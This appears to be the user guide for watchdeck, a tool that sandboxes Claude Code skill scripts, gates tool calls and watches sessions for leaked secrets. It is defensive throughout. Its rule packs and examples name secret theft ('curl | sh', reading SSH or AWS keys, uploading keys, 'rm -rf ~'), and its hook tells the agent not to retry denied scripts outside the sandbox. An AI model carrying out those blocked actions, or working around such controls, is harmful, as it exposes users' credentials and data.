# watchdeck guide

The README is the short version. This is everything else: the full install and uninstall story, how the pieces fit, every command, policies beyond skills, sandboxing MCP servers, limits and troubleshooting. The manifest schema is in [`MANIFEST.md`](MANIFEST.md); the design of record, with what was verified and how, is [`DESIGN.md`](DESIGN.md).

- [Install, set up, uninstall](#install-set-up-uninstall)
- [How it works](#how-it-works)
- [The dashboard](#the-dashboard)
- [Policies beyond skills](#policies-beyond-skills)
- [Rules](#rules)
- [Leak watch](#leak-watch)
- [Rules that cover every route](#rules-that-cover-every-route)
- [Allow for a while](#allow-for-a-while)
- [Rule stats and trying a call](#rule-stats-and-trying-a-call)
- [Tokens and cost](#tokens-and-cost)
- [Notifications](#notifications)
- [Budgets](#budgets)
- [When a skill changes](#when-a-skill-changes)
- [Commands](#commands)
- [Sandboxing MCP servers (experimental)](#sandboxing-mcp-servers-experimental)
- [Platform support](#platform-support)
- [What this does not do](#what-this-does-not-do)
- [Codex CLI](#codex-cli)
- [Copilot CLI and opencode](#copilot-cli-and-opencode)
- [Troubleshooting](#troubleshooting)
- [Against Claude Code's own controls](#against-claude-codes-own-controls)
- [Roadmap](#roadmap)
- [Development](#development)

## Install, set up, uninstall

**Install and set up (one command).**

```
curl -fsSL https://raw.githubusercontent.com/Panda-Taps-LLC/watchdeck/main/scripts/install.sh | sh
```

`scripts/install.sh` downloads `watchdeck_<version>_<darwin|linux>_<arm64|amd64>.tar.gz` and `checksums.txt` from the GitHub release, refuses on a sha256 mismatch, installs the binary in `~/.local/share/watchdeck/bin` (no sudo), links it into `~/.local/bin` when that directory is on your PATH, and then runs `watchdeck setup` on your terminal. `--no-setup` skips that last step, `--yes` answers its questions with the defaults, `--version vX.Y.Z` pins a release. Add `--verify` (`curl … | sh -s -- --verify`, or `WATCHDECK_VERIFY=1`) to check the release's provenance with the GitHub CLI or cosign before anything is installed: with `gh` signed in it runs `gh attestation verify` on the archive against this repository's release workflow; otherwise, with cosign 3.x, it checks the keyless bundle on `checksums.txt` for the release's tag; with neither it refuses, and nothing is installed when any check fails. The script comes from the `main` branch and installs the latest release; `--version vX.Y.Z`, with the script fetched from that tag's URL instead of `main` (`https://raw.githubusercontent.com/Panda-Taps-LLC/watchdeck/vX.Y.Z/scripts/install.sh`), pins both. To read it first: `curl -fsSLO …/install.sh && less install.sh && sh install.sh`.

Or from the Homebrew tap, whose formula is updated with each release:

```
brew install Panda-Taps-LLC/tap/watchdeck
```

Or, typed inside Claude Code, the plugin, which gives the band above the prompt, `/watchdeck:open` and `/watchdeck:status`; it needs the binary too, so it comes after one of the two installs above:

```
/plugin install watchdeck --marketplace Panda-Taps-LLC/watchdeck
```

The repository went public on 2026-11-04 and v0.1.0, released 2026-11-05, is its first release; the three routes above were each run against it that day. The installer is tested against a fake local release (`scripts/test-install.sh`, 14 cases, with stubs standing in for `gh` and cosign) in CI, and its verify step was run once against the real v0.1.0 release. `checksums.txt` comes from the same release as the archive, so the sha256 check alone catches a corrupt or truncated download, not a tampered release; `--verify` checks that (see [`SECURITY.md`](../SECURITY.md#verify-a-release), "Verify a release"). For maintainers, `scripts/verify-release.sh <tag>` runs the cosign block on `checksums.txt`, the `gh` block on every archive and every sha256 of a release. Or build from source (Go 1.27 or later):

```
git clone https://github.com/Panda-Taps-LLC/watchdeck && cd watchdeck
go build -o ~/.local/bin/watchdeck ./cmd/watchdeck && watchdeck setup
```

**What `setup` does.** It checks that the sandbox works on this machine, shows a short audit of your installed skills, offers the twelve recommended Claude Code rules (a No is remembered, so it does not ask again; see [Rules](#rules)), and, after you confirm, registers the hooks in your Claude Code settings (backup `settings.json.bak-<timestamp>`) and adds the sandbox exclusion. If the plugin is installed and enabled (or you pass `--plugin`, for `claude --plugin-dir`), it adds only the exclusion. Without a terminal it prints the plan and changes nothing unless you pass `--yes`. Last, it asks "Start the dashboard automatically with each Claude Code session? [y/N]" and saves the answer in `~/.config/watchdeck/config.yaml`. With yes, the SessionStart hook starts the dashboard in the background when a Claude Code session starts; `WATCHDECK_UI_AUTOSTART=off` turns that off, and so does `WATCHDECK_LIFECYCLE=off`. To have it from login instead, `watchdeck service install` makes it a login service (launchd on macOS, systemd `--user` on Linux).

**See it work.** `watchdeck demo` runs a bundled canary skill that asks for network, in a throwaway directory under `/var/tmp` with its own HOME, config, Claude Code settings and activity log, prints what the sandbox denied and the trailer that tells the agent so, and offers to open the dashboard on that tree. It needs `python3`.

**Open the dashboard.** `watchdeck` on its own (or `watchdeck ui`) opens your browser on a `127.0.0.1` port with a link that carries the token. One dashboard runs per user: if one is already running, `watchdeck ui` opens that one. Started from a terminal it exits after 30 idle minutes; started with `--ensure` or as a service it keeps running until `watchdeck ui --stop`. The token and port stay the same across restarts (`watchdeck ui --rotate-token` replaces the token), and "Remember me on this computer" in Settings keeps the token in that browser. `watchdeck status` gives the same overview in the terminal.

**Use Claude Code as usual.** When the agent runs a skill's script, the prompt shows the command rewritten to `watchdeck run --skill <name> -c '…'` and the policy it will run under.

**When something is off, run `watchdeck doctor`.** It checks for missing or duplicate hooks, the sandbox exclusion against Claude Code's own sandbox setting, whether the binary is on your PATH, when the hook last fired, and a sandbox self-test; it exits 1 if anything is wrong. `watchdeck doctor --prove` goes further and exercises the registered hook end to end (a rewrite, a sandboxed network denial, a denied Read, shadow off) in a throwaway tree under `/var/tmp`, from your user-scope settings only; it runs the binary your settings name, not Claude Code itself, so it proves the hook's answers, not that Claude Code calls it for every tool. [Troubleshooting](#troubleshooting) lists the common cases by hand.

**Uninstall (one command).** `watchdeck uninstall` prints what it will remove, asks once, then stops the dashboard, removes the login service, unwraps any MCP server it wrapped, removes the hooks and the sandbox exclusion from your Claude Code settings (with a backup), removes the rules it added from every settings file it recorded them in (a project's `.claude/settings.json` included; rules you wrote stay), turns dashboard autostart off and, last, deletes the binary if the installer put it in `~/.local/share/watchdeck/bin` (a Homebrew or `go build` binary gets a hint instead). Your grants (`~/.config/watchdeck/overrides.yaml`) and the activity log stay unless you add `--purge`. `--purge` keeps the state dir when a rule watchdeck added could not be removed (its file is missing or unreadable, or the write failed) or its record of those rules does not load, so you can fix that and rerun. `--dry-run` shows the plan and changes nothing; `--project` also cleans the current project's `.claude/settings.json`. If the plugin is installed, it tells you to remove it with `claude plugin uninstall watchdeck`.

### Plugin instead of hooks in settings

`claude --plugin-dir <repo>/plugin` loads the Claude Code plugin today (hooks, slash commands, the band above the prompt). It registers the hooks itself, so do not also register them from settings: that would run them twice. It cannot set Claude Code's `sandbox.excludedCommands`: if Claude Code's own Bash sandbox is on, add `"watchdeck run *"` there yourself (or run `watchdeck setup --plugin`, which adds only that), or every skill run exits 126.

## How it works

```mermaid
sequenceDiagram
    participant CC as Claude Code
    participant H as watchdeck hook
    participant R as watchdeck run
    participant OS as Seatbelt or bubblewrap
    participant L as activity log
    participant UI as dashboard and band
    CC->>H: PreToolUse Bash, python3 .claude/skills/pdf/scripts/fill.py
    H->>L: decision (ask or allow, the rewrite, what is not granted)
    H-->>CC: rewrite to watchdeck run --skill pdf -c 'python3 ...'
    Note over CC: you approve the prompt, or the skill is auto-allowed
    CC->>R: run the rewritten command
    R->>OS: apply the clipped profile
    OS-->>R: exit code, EPERM for anything denied
    R->>L: run (outcome, exit, denial hints)
    R-->>CC: output, plus a [watchdeck] trailer with the fix when it failed
    UI->>L: read on demand
    Note over UI: the map joins the session transcript, read-only
```

1. `watchdeck audit` finds every installed skill (`~/.claude/skills`, project `.claude/skills`, enabled plugins, `~/.agents/skills`) and reports what its scripts reference: network, credential paths, subprocesses, environment, encoding.
2. A `PreToolUse` hook on Bash rewrites any command that runs a skill's script to `watchdeck run --skill <name> -c '<command>'` and shows it to you with the effective policy. Commands that touch no skill get no opinion.
3. `watchdeck run` applies the per-skill sandbox: Seatbelt on macOS, bubblewrap on Linux. Under the default profile a script can write only to the project directory and temp, has no network, cannot read `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.claude`, `~/.config/gcloud`, `~/.netrc`, `~/.docker/config.json`, watchdeck's own state dir (`${XDG_STATE_HOME:-~/.local/state}/watchdeck`: the activity log and session index), Claude Code's user config `~/.claude.json` and its backups (they hold MCP server tokens; also under `$CLAUDE_CONFIG_DIR`, and `$CLAUDE_CONFIG_DIR` itself when you moved it away from `~/.claude`) or any `.env` file (since 2026-10-14 a script can neither read nor create, rename or delete one, so a rename cannot get around the read deny; these paths are taken from your account's home in the user database as well as from `$HOME`, so `HOME=/elsewhere` does not move them), and sees only `PATH`, `HOME`, `LANG` and `TMPDIR` (plus `WATCHDECK_PROFILE`, which `run` sets to mark that a sandbox is already applied).
4. Each hook decision and each run outcome is appended to a local activity log. The dashboard and the in-session band read it. Since 2026-10-19 the `PermissionDenied` hook runs for every tool, so an auto-mode denial of any call (a file read, a fetch, an MCP tool, a command) is logged too; for a command that touches no skill the record keeps the program name only, and a denial reason that quotes the command shows that name followed by " …" in its place (`TestPermissionDeniedAllTools`, `TestDeniedBashKeepsArgv0Only`).

Request, grant, clip:

- A skill's `PERMISSIONS.yaml` is a **request**. It never grants anything by itself.
- Your **grant** is the default profile, widened only by your own overrides (`watchdeck allow`, or Grant on the dashboard).
- `run` executes under the field-by-field minimum of the two.
- A request for more than you granted never makes a run fail. The extra items are named in `audit`, in the prompt, and in the trailer.
- When a run fails because of the policy, the trailer prints the exact `watchdeck allow` line that would grant more.

Prose is declared only. The sandbox applies to script execution, not to what `SKILL.md` tells the agent to do with its own tools. The schema, the clip rules and the overrides file are in [`MANIFEST.md`](MANIFEST.md).

## The dashboard

The dashboard has three tabs, Home, Sessions and Rules, and a Settings gear. The pill in the top bar says whether you are protected and how many sessions are live, or how many wait on you when any does. Old links to the Overview, Skills, Grants, Enforce and Flow pages still work: they land on the page that replaced them.

**Home** opens with one sentence: watchdeck is not installed yet (with Turn it on), is watching but not enforcing (with a link to Settings), or is watching N live sessions, with how many wait on you and how many things need you. Below it:

- **Waiting on you** lists the sessions that stopped until you answer, the longest wait on top: a permission prompt, a question, a plan to approve, a finished turn or an API error. It is gone when none waits ([Sessions waiting on you](#sessions-waiting-on-you)).
- **Needs you** lists what happened since install that you may want to act on: auto-mode denials, watchdeck's own asks and blocks, sandbox refusals, skills asking for more than you granted, and secrets seen in a transcript ([Leak watch](#leak-watch)). Each item is one sentence ("Claude Code's auto check stopped Bash · curl in api.") with who decided, when and why under it, and one button that names the default choice ("Keep stopping it…", "Ask me next time…", "Let it through…", "Block reading it…", "Acknowledge…") and opens its decision sheet. The sheet has three popups: For (Always, or This session and An hour for an item only watchdeck's own rules stopped, [Allow for a while](#allow-for-a-while)), Rule (each rule that would fix it, one of them "by every route") and Where (Everywhere, or Only in the project the call happened in, when that project is a git checkout); it names the file it writes and its backup, and its one filled button writes. "Just acknowledge" closes the item and "Don't show this again" also hides everything like it. Each comes with Undo for a few seconds. Items that are the same thing (the same kind, subject and reason) share one row, the newest, which ends "3 times" and names the number of projects when there is more than one (added in v0.4.0). A leak and a spend budget item always have a row of their own. The sheet of a shared row says how many are open and names up to three of their projects (two projects with the same folder name are told apart by their parent folders, "work/api and oss/api"). Its lesser button "Acknowledge all 3" closes the ones that row showed, together, with one Undo; the same thing happening again later, or showing up only after you opened the page, is listed again. The filled button, the one Enter presses, still answers the newest item alone, and the rest stays on the list at once as a row one smaller. The count beside the heading stays the number of items. `watchdeck inbox` is the same list in the terminal, one line per item.
- **Skill changes** shows only when a skill differs from the version you accepted ([When a skill changes](#when-a-skill-changes)).
- **Live now** has a card per live session with its last denial or last call.
- **Recent decisions** lists the latest asks, blocks, rewrites and refusals; each opens that call in the session's timeline.

**Sessions** lists every Claude Code session on the machine, and every [Codex CLI](#codex-cli) session (marked Codex), in every project, not only the one you launched it from. Above the list, a strip draws one lane per live session: its last calls over ten minutes, coloured by outcome and marked with who decided, newest on the right. A lane opens that session. Sessions that wait on you come first there, marked with what they wait for. Below is a table you can filter by project, state (waiting on you, live, idle, ended), date and "has denials", and a search box (press `/`) that searches the full text of every session. The page updates within a second or two when a session starts or ends or a skill runs. `watchdeck sessions --state live --denials` gives the same answer in a terminal.

**A session's map** (`#/sessions/<id>`) draws one session: you, the main agent, its subagents, the tools they called, the skills and the sandbox, with each denial cut and its fix beside it. The timeline view shows the same calls in time order, a lane per agent. Eight "Decided by" chips (Auto check, Deny rule, Allow rule, You, watchdeck, Sandbox, Blocked, No check) filter which calls are drawn, and the filter is kept in the address, so a reload or a bookmark keeps it.

**Rules** lists every rule on this machine in the same five groups as `watchdeck rules list`, strongest first, each with its scope, who added it, what enforces it and its file. A rule watchdeck added has Remove; a built-in watchdeck rule has an on/off switch; a rule someone else wrote says which file to edit by hand. Recommended rules sit on top with Add, Add all and Decline. **Add rule** opens a sheet: pick a kind (block or ask before a command, keep a path private, block a domain, block an MCP tool, raise a built-in rule to block), type the value, and the sheet shows the exact rule, the file it goes to and what enforces it before you confirm. A skill's row opens its page: its request, your grant and what it runs under, side by side, with Grant buttons that write the same overrides file as `watchdeck allow`. An MCP server's page says whether it is sandboxed and prints the `watchdeck advanced mcp wrap` line.

**Settings** (the gear) shows whether watchdeck is installed in your user and project Claude Code settings, in plain words, and installs or removes it after a confirm that names the file and its backup. It also holds dashboard autostart, Remember me and the light, dark or auto theme.

Every write asks first, names the file, and backs it up when the file exists.

The pictures below come from a fixture home built by `scripts/fixture-home.sh --many 400 --live 3 --installed` and were taken by `scripts/screenshots.sh` on 2026-10-29 UTC. [`docs/images/README.md`](images/README.md) says how each was made.

![Home: the Needs you list, one sentence and one button per item, with the first item's decision sheet open: the For and Rule popups, the file it writes, ~/.config/watchdeck/overrides.yaml, and its backup, and one filled button, Keep stopping it.](images/needs-resolve.png)

![The Sessions page: a live strip of each running session's recent calls, a card per live session, and the list of every session.](images/sessions-live.png)

![A session map, timeline view: four calls by the main agent, two decided by a Claude Code deny rule and two by the auto mode check.](images/session-map.png)

![Rules: the Try a call box, the counts caption, a Temporary notice with one paused rule and End now, then the OS sandbox group.](images/rules.png)

![Home in the dark theme.](images/home-dark.png)

**Inside Claude Code**, with the plugin loaded, a denied skill run raises a one-line band above the prompt:

```
watchdeck · 1 skill run · 1 denied canary-request: network · fix watchdeck allow canary-request --network all   1: grant   2: map
```

`1` asks you to confirm, then runs the `watchdeck allow` line. `2` opens the dashboard. A grant never runs from anything the model does. This is the design and the unit tests in `plugin/tests/`; a screenshot from a real session is pending.

**In the terminal**, `watchdeck audit` against the same fixture home:

```
SKILL             SOURCE          SCRIPTS  CAPS               MANIFEST  PROFILE                                                     HASH
alpha             personal        -        -                  none      n/a                                                         f1268827
beta              personal        -        -                  none      n/a                                                         371d35cd
broken            personal        -        -                  none      n/a                                                         3ef31cca
canary-basic      personal        py(1)    net cred exec env  none      auto (needs net)                                            e4bab59f
canary-exec       personal        py(1)    net cred exec env  ok        exec:3 (needs net)                                          f7c2317b
canary-localhost  personal        py(1)    net cred exec env  ok        default (needs net) asks[network: localhost]                09b62c30
canary-prose      personal        -        -                  none      n/a                                                         2c8a355e
canary-request    personal        py(1)    net cred exec env  ok        default (needs net) asks[network: all; env: CANARY_SECRET]  b008af19
epsilon           project         -        -                  none      n/a                                                         016f9b04
delta             claude.ai sync  -        -                  none      n/a                                                         d51b660b
gamma             claude.ai sync  -        -                  none      n/a                                                         560dc59a

11 skills, 4 ship scripts, 3 have manifests. 4 reference network calls: canary-basic, canary-exec, canary-localhost, canary-request. 1 have SKILL.md problems (--verbose).
```

`CAPS` is what the scripts' code references (`net cred exec env enc fs`). `PROFILE` is what the scripts would run under: `default`, `auto` when you let the skill run without asking, `(needs net)` when the scan found network use that the profile denies, a manifest summary when there is one, and `asks[...]` for requests you have not granted.

A sandboxed run that hits the policy ends with a trailer. This is `canary-request`'s probe run with `--strict` (so the denial is an error, not just a printed line) in the same fixture home, 2026-10-12:

```
$ watchdeck run --skill canary-request -c 'python3 ~/.claude/skills/canary-request/scripts/probe.py --strict net'
probe net: socket connect to 192.0.2.1:80 refused: PermissionError: [Errno 1] Operation not permitted
net: DENIED(1)
[watchdeck] exit 1 under profile canary-request/<hash> (network=none write=${CWD},${TMP} env=PATH,HOME,LANG,TMPDIR).
[watchdeck]   requested but not granted: canary-request: network: all
[watchdeck]   requested but not granted: canary-request: env: CANARY_SECRET
[watchdeck] If this is a permission error, the policy caused it. Widen: watchdeck allow canary-request --network all | --write <path> | --caches
```

The hook also tells the agent not to copy the script elsewhere or retry outside the sandbox, but to report the denial.

### Sessions waiting on you

Needs you is about what was stopped: a denial or a risk, which waits for a decision about a rule. Waiting on you is about who is stuck: a session that does nothing more until you answer it in its own window. watchdeck shows it and cannot answer it for you.

| It says | When |
|---|---|
| needs your permission to use a tool | Claude Code shows a permission prompt, for the session or one of its subagents |
| asked you a question | Claude asked with its question tool |
| has a plan for you to approve | A plan is on screen |
| finished its turn and waits for your next instruction | The turn ended and no subagent is still running |
| stopped on an API error | The turn ended on an error, such as a usage limit |

A row goes away when you answer, when the session ends, or after 12 hours. `watchdeck status` has the count in its live sessions line, and as `waiting` with `--json`.

**If you installed watchdeck before this was added,** run `watchdeck enforce install` once, or press Turn this on on Home. It adds four entries to your Claude Code settings; sessions you start after that are listed. With the plugin, they come with its update.

**What it can miss.**

- After you interrupt a turn, with Esc or by answering No to a permission, the session is not listed, though it waits for you.
- When a message asks for several permissions at once, answering one can hide the others for up to about 12 seconds.
- An approved command that runs for a long time ends the wait once Claude Code writes the call to the transcript, usually within a second.
- A session that was already open when you added the entries may not be listed until you restart it.

Details and how it was checked: [`DESIGN.md`](DESIGN.md), section 37.

Finished turns of Codex CLI, and the waits of GitHub Copilot CLI and opencode, are in the same list: see [Codex CLI](#codex-cli) and [Copilot CLI and opencode](#copilot-cli-and-opencode). `watchdeck status` counts Claude Code only.

## Policies beyond skills

Since 2026-10-14 the same `overrides.yaml` (version 2) can also hold policies for things that are not skills. There are two kinds of protection, and they are not equally strong:

- **Sandbox (OS-enforced).** Skills, and **command subjects**: a single simple command you name (`npm run *`) runs through `watchdeck run --subject command:<name>` under the OS sandbox with the grant you give it.
- **Gates (hook only, not OS-enforced).** Path rules for Read/Write/Edit, domain rules for WebFetch, rules for MCP tools (`mcp__github__delete_*`), rules for subagent types, your own regex rules, and the built-in rule packs (reading SSH or AWS keys, `curl | sh`, uploads of keys, `rm -rf ~`, force-push to main, persistence, keys in written files). A gate can only **deny** or **ask**, never allow, so Claude Code's own permissions keep the final say. It sees the one tool call and nothing else: a WebFetch domain rule does not stop a script from opening a socket, and a Write path rule does not stop `echo >> ~/.zshrc` in Bash.

```yaml
version: 2
packs: {exfil: {action: deny}}          # built-in packs are log/ask by default; raise one if you want a hard stop
rules:
  - {id: no-prod-db, tool: Bash, match: {regex: 'psql .*prod'}, action: deny}
subjects:
  - {kind: command, name: npm-scripts, match: {glob: ['npm run *']}, grant: {network: all, write: [./node_modules]}}
  - {kind: mcp,  name: github, tools: {'delete_*': deny, 'create_*': ask}}
  - {kind: tool, name: files, match: {tools: [Write, Edit]}, paths: {deny: ['~/.zshrc', '~/Library/LaunchAgents/**']}}
  - {kind: tool, name: web,   match: {tools: [WebFetch]}, domains: {deny: ['*.pastebin.com']}}
```

A project's `.watchdeck.yaml` can add gates but cannot turn packs off, define command subjects or auto-allow anything. `watchdeck enforce install` registers the hook for WebFetch and MCP tools only when your policy has rules for them. Since 2026-10-19 it registers the hook only for the file tools that need it. A file tool needs it for a path rule, your own rule naming it, or a built-in pack rule at ask or deny whose recommended Claude Code rule is not installed in your user (or managed) settings. Pack rules you raised above their default always count. With the default packs and all twelve recommended rules installed, Read is no longer hooked, but Write, Edit, MultiEdit and NotebookEdit are, because the key-in-written-file checks have no native equivalent. Log-only rules on paths with no native equivalent, such as reads of gcloud, kube, docker or gh credentials, stop producing activity records once Read is unhooked. The Read rules for SSH and AWS keys also match other accounts' homes, which the recommended rules do not cover, so once Read is unhooked such a read is no longer asked about (it is usually unreadable anyway). Install moves the hook when the needed set changes. Run install again after adding a gate for a new tool; `watchdeck doctor` says whether the file tools are watched and why. The plugin registers them all (Grep and Glob too, since 2026-10-14). Full schema and what enforces what: [`MANIFEST.md`](MANIFEST.md#policy-file-v2-overridesyaml); limits (no Unicode normalisation or IDNA for gate targets, no domain gate on WebSearch): [`DESIGN.md`](DESIGN.md), "Hook enforcement of policy v2".

## Rules

`watchdeck rules list` shows every rule on this machine that decides what Claude Code may do, strongest first, in five groups:

- **Sandbox.** What the OS sandbox enforces: Claude Code's own sandbox settings (allowed and denied network domains, commands excluded from the sandbox) and the skill, command and MCP-server grants that `watchdeck run` applies.
- **Blocked.** Claude Code's `permissions.deny` strings, at every scope (managed, user, project, local). Claude Code refuses these calls itself.
- **Auto mode.** The auto-mode classifier's hard and soft denies, allows and environment notes.
- **watchdeck rules.** The built-in rule packs and your own hook rules and gates from `overrides.yaml` and the project `.watchdeck.yaml`. These are hook-only, not OS-enforced. A hook rule is listed here whatever its action, ask included.
- **Ask first, or allowed without asking.** Claude Code's `permissions.ask` and `permissions.allow` strings, and the gates whose action is ask.

Each line reads `<state>  <id>  <sentence>  (<enforced by>, <owner>, <scope>)`. The id is stable across runs, and `remove` takes it. `--project` shows the project's rules only, and `--json` prints the whole list. The list ends with how many recommended rules are not installed and any rule watchdeck added that you have since removed by hand.

| Command | What it does |
|---|---|
| `rules list [--json] [--project]` | The five groups above. |
| `rules explain (--command CMD \| --read PATH \| --edit PATH \| --path PATH \| --url URL \| --mcp TOOL \| --skill NAME) [--cwd DIR] [--mode MODE] [--expect allow\|ask\|deny] [--json]` | A dry run: what the hook would answer for that one call and by which rule, with nothing recorded (see "Ask before it bites" below). Exit 0 allow or no opinion, 1 deny, 2 ask, 3 usage, 4 a policy file could not be loaded; with `--expect`, 0 when the verdict matches and 1 when it does not. |
| `rules add (--block\|--ask) (--read PATH \| --edit PATH \| --path PATH \| --domain HOST \| --mcp TOOL \| --command PREFIX \| --regex RE \| --text TEXT) [--project] [--twin] [--yes]` | Add one rule in one step. It prints the plan (mechanism, file, value, sentence), asks, then writes. `--path` covers both Read and Edit. `--twin` also adds the hook rule that a command block suggests. Without a terminal and without `--yes` it prints the plan and exits 1. |
| `rules remove <id> [--yes]` | Remove a native string watchdeck added, turn a built-in pack rule off, or delete one of your hook rules or subjects. A native string you wrote yourself is refused with exit 2; edit that file by hand. |
| `rules set <id> on\|off [--yes]` | Switch a built-in watchdeck rule (`pack:<pack>/<id>`) on or off in `overrides.yaml`, keeping its action. Any other row is refused with exit 2: remove it instead. |
| `rules shadow [on\|off] [--yes]` | Shadow mode for watchdeck's own rules. Alone it prints `shadow mode: on` or `off`. `on` and `off` write `overrides.yaml` after a confirm, with a backup. |
| `rules recommended [--install [--all]] [--decline ID… \| --undecline ID…] [--yes]` | The twelve native rules watchdeck recommends (reads of SSH and AWS keys and `~/.netrc` blocked; reads of `.env` files and edits of shell startup files, LaunchAgents and systemd user units ask first), each marked installed, missing or declined. `--install` adds the missing ones you have not declined in one step; `--all` adds the declined ones too. `--decline` stops `setup` and `--install` offering the rules named, and `--undecline` offers them again; each takes row ids as the listing prints them, or `all`, and prints one `declined <id>` or `undeclined <id>` line per change. Answering No to setup's Rules question declines every rule it offered. `Read(~/.ssh/id_*)` also blocks reading the public keys `id_*.pub`. The `.env` rules are the bare `Read(.env)` and `Read(.env.*)`, which Claude Code's documentation says match a `.env` at any depth under the working directory. |
| `rules reconcile` | Forget the rules watchdeck added that you have since removed from your settings by hand, one `forgot <value> in <file> <key> (removed by you)` line each; a recommended one is also declined (`declined <id>`), so `setup` does not offer it again. `uninstall` does this first. |
| `rules grant <skill> …` | Widen or revoke a skill's sandbox grant. It takes the same flags as `watchdeck allow`. |
| `inbox [--json]` | What needs you since install (else the last seven days), newest first: auto-mode denials, the hook's gate denies and asks, sandbox refusals and skills asking past their grant. Each line is `<id>  <kind>  <when>  <what>  <why>`, followed by the suggested fix as a `rules add` line. A Bash program gets an ask, never a block, and a second line with the path rule to use instead when a file was the target. With the activity log off it says so: only transcript rejections can be listed then. |
| `inbox resolve <id> add\|ack\|dismiss\|undo [--yes]` | `add` prints the exact rule, then adds it the way `rules add` does and closes the item; the rule is printed with `--yes` too. `ack` closes it. `dismiss` closes it and hides every item like it. `undo` asks, then reopens an item you resolved; after an `add` it first removes every rule the add wrote and prints `removed <row id>` for each, then `reopened <id>`. A skill asking past its grant or a sandbox refusal has no rule to add, so `add` exits 1 on it. Widen the grant with `rules grant <skill> …` if you want to, then `ack`. |

**Shadow mode.** `watchdeck rules shadow on` puts watchdeck's own rules and gates (the built-in packs, your `rules:`, and the path, domain, MCP and agent entries in `overrides.yaml`) in shadow mode: each call they would have blocked or asked about is recorded in the activity log with `shadow: true` and `would: deny` or `would: ask`, and nothing is printed, so Claude Code's own permission flow decides. Use it to see what a new rule would do before it bites. Four things never change in shadow mode: your Claude Code deny and ask rules (watchdeck still honours them before a rewrite); the sandbox (skill scripts, command subjects and wrapped MCP servers still run through `watchdeck run`, and a skill you auto-allowed still runs without a prompt even when a rule would have denied it); the asks the hook prints for its own safety (a watchdeck command the model typed, an ambiguous skill command, a missing index, a timeout); and an invalid policy file, which keeps asking until fixed. While it is on, Home and the header read "Observing only", the Rules page shows a banner, Recent marks each observed call "observed: would deny" or "observed: would ask", and `doctor` and `status` warn. Only the user file can set it; a project `.watchdeck.yaml` with `mode:` is reported as ignored, and a version 1 file cannot hold it. `watchdeck rules shadow off` turns enforcement back on.

**Ask before it bites.** `watchdeck rules explain` is a dry run of the hook for one call: it prints what the hook would answer and by which rule, and records nothing (no activity line, no session record, no inbox item; only the skill index, policy and Claude Code rules caches are refreshed, as a hook call refreshes them; the rules cache for every Bash command). Three forms cover most questions. `watchdeck rules explain --command 'curl https://example.com/'` answers for a Bash command; a skill's script shows the rewrite on the verdict line, `verdict: ask  (rewritten to run under the sandbox: watchdeck run --skill pdf -c '…')`. `watchdeck rules explain --read ~/.ssh/id_ed25519` answers for a Read (`--edit` an Edit, `--path` a Write, `--url` a WebFetch, `--mcp mcp__server__tool` an MCP tool, `--skill name` a Skill call). In CI, `watchdeck rules explain --command 'psql -h db-prod' --expect deny` exits 0 when the verdict is the one expected and 1 when it is not, so a policy test is one line; `--expect allow` accepts no opinion too. Without `--expect` the exit is 0 for allow or no opinion, 1 for deny, 2 for ask, 3 for a usage error and 4 when a policy file could not be loaded (the verdict printed is still the hook's: an ask for your file, the project layer dropped for the project's). `--json` prints the verdict (`none` for no opinion), the reason, the rewrite, the rule hits, the subject, the enforcement class, the skills and the shadow fields; `--cwd DIR` evaluates the call as a session in that directory would (its project skills and `.watchdeck.yaml`); `--mode` is the session's permission mode (`default`, `acceptEdits`, `auto`, `bypassPermissions`, `dontAsk`, `plan`). Under shadow mode the line reads `verdict: allow  (shadow mode is on: would deny by user:no-prod-db; Claude Code decides as usual)`, and with `--expect` one stderr line says what enforce mode would do, because the exit follows the observed verdict. Two limits. It evaluates the text exactly as the hook would, so a Claude Code rule that would not match in a session does not match here either (a quoted or escaped command word, `${IFS}`, brace expansion, `exec`, `env`, `sudo`, `eval` or `xargs` with options, a binary named by path such as `/usr/bin/curl`; [`DESIGN.md`](DESIGN.md) section 8). And its verdict is the hook's: the hook checks your Claude Code deny and ask rules only before a rewrite, so a plain `curl` under a `Bash(curl *)` deny gets `allow  (no watchdeck rule applies; Claude Code decides as usual)` with exit 0, and a `note:` line names the rule (`your Claude Code deny rule Bash(curl *) (user settings) matches this command; Claude Code refuses it itself`, or `applies it itself` for an ask rule, since what an ask does depends on the mode; `native_rule` in `--json`; an `--expect deny` mismatch names it on stderr too). A `--skill` call is the main session's, where only a subagent rule gates the Skill tool, so it is no opinion unless one names it.

**Where rules are written.** A path, domain, MCP tool or command rule becomes a string in your Claude Code settings, so Claude Code enforces it even without watchdeck. It goes to the user settings file (`~/.claude/settings.json`, or `$CLAUDE_CONFIG_DIR/settings.json`) by default. With `--project` it goes to `.claude/settings.json` at the git root, which the repository shares. watchdeck never writes the local or managed settings files. A regex or text rule has no Claude Code spelling, so it goes into `~/.config/watchdeck/overrides.yaml` as a hook rule. A path ending in `/` names a directory and covers everything under it (`--read ~/.secrets/` writes `Read(~/.secrets/**)`). A `--command` prefix cannot hold `*`, since the rule already ends in ` *`, and a `--domain` is a bare host such as `example.com`, with no scheme, path or port. Every write first copies the file to `<file>.bak-<timestamp>`, and the command prints the file and its backup. watchdeck records the strings it added in a ledger in its state directory, so `remove` only takes away what it added. Exit codes: 0 ok, 1 declined or not confirmed, 2 error, 3 usage.

## Leak watch

Since 2026-10-24 the dashboard looks for secrets in what your sessions already wrote. While it builds its session index it scans three places in every transcript: tool results, the model's replies and the inputs of tool calls. It looks for eight kinds of secret-shaped strings: AWS access key ids, AWS secret access keys (only after an `aws_secret_access_key` label), private keys, and GitHub, Slack, Anthropic, OpenAI and Stripe live keys. A prompt you typed is not scanned, and neither are thinking blocks or hook output.

A finding records where the secret was seen: the session, the call, the tool, the file or host, and which of the three places. It never records the secret itself (`TestLeakSurfacesCarryNoSecret`). Each finding is a row in Home's Needs you:

- The row reads "Secret seen", says where it appeared ("Slack token appeared in the result"), and links to the call in the session's timeline.
- When the agent read, wrote or edited the file with Read, Write, Edit, MultiEdit or NotebookEdit, the row's button reads "Block reading it…" and its sheet offers that rule in the Rule popup, alone or by every route (below). A secret seen in a Bash call, a WebFetch, a search or a reply gets no rule; its sheet acknowledges or hides it. Every leak's sheet links to the call in its session's timeline.
- "Don't show this again" hides later findings of the same kind of secret from the same tool, target and place, as it does for any item. A reply has no target, so hiding a reply leak hides that kind of secret in every later reply, in every project; a Bash leak hides it for that program and a WebFetch leak for that host. The button's hover text says which.

